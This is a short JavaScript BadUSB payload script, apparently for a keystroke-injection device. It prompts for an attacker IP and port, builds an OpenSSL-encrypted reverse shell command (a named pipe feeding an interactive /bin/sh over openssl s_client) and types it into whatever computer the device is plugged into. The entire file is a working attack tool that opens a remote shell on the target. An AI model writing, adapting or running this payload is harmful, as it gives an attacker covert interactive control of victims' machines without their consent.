var dialog = require("dialog");
var badusb = require("badusb");

var ip = dialog.prompt("",15,"IP:")
var port = dialog.prompt("",5,"Port:");
if (ip && port) {
    dialog.info("Connecting to " + ip + ":" + port);
    console.log("Connecting to " + ip + ":" + port);
}

//OpenSSL reverse shell command
var cmd="mkfifo /tmp/s; ip='" + ip + "';port=" + port + ";/bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect $ip:$port > /tmp/s; rm /tmp/s";

if (badusb.setup()) {
    badusb.println(cmd);
    console.log("BadUSB mode enabled");
} else {
    dialog.info("BadUSB not available");
    console.log("BadUSB not available");
}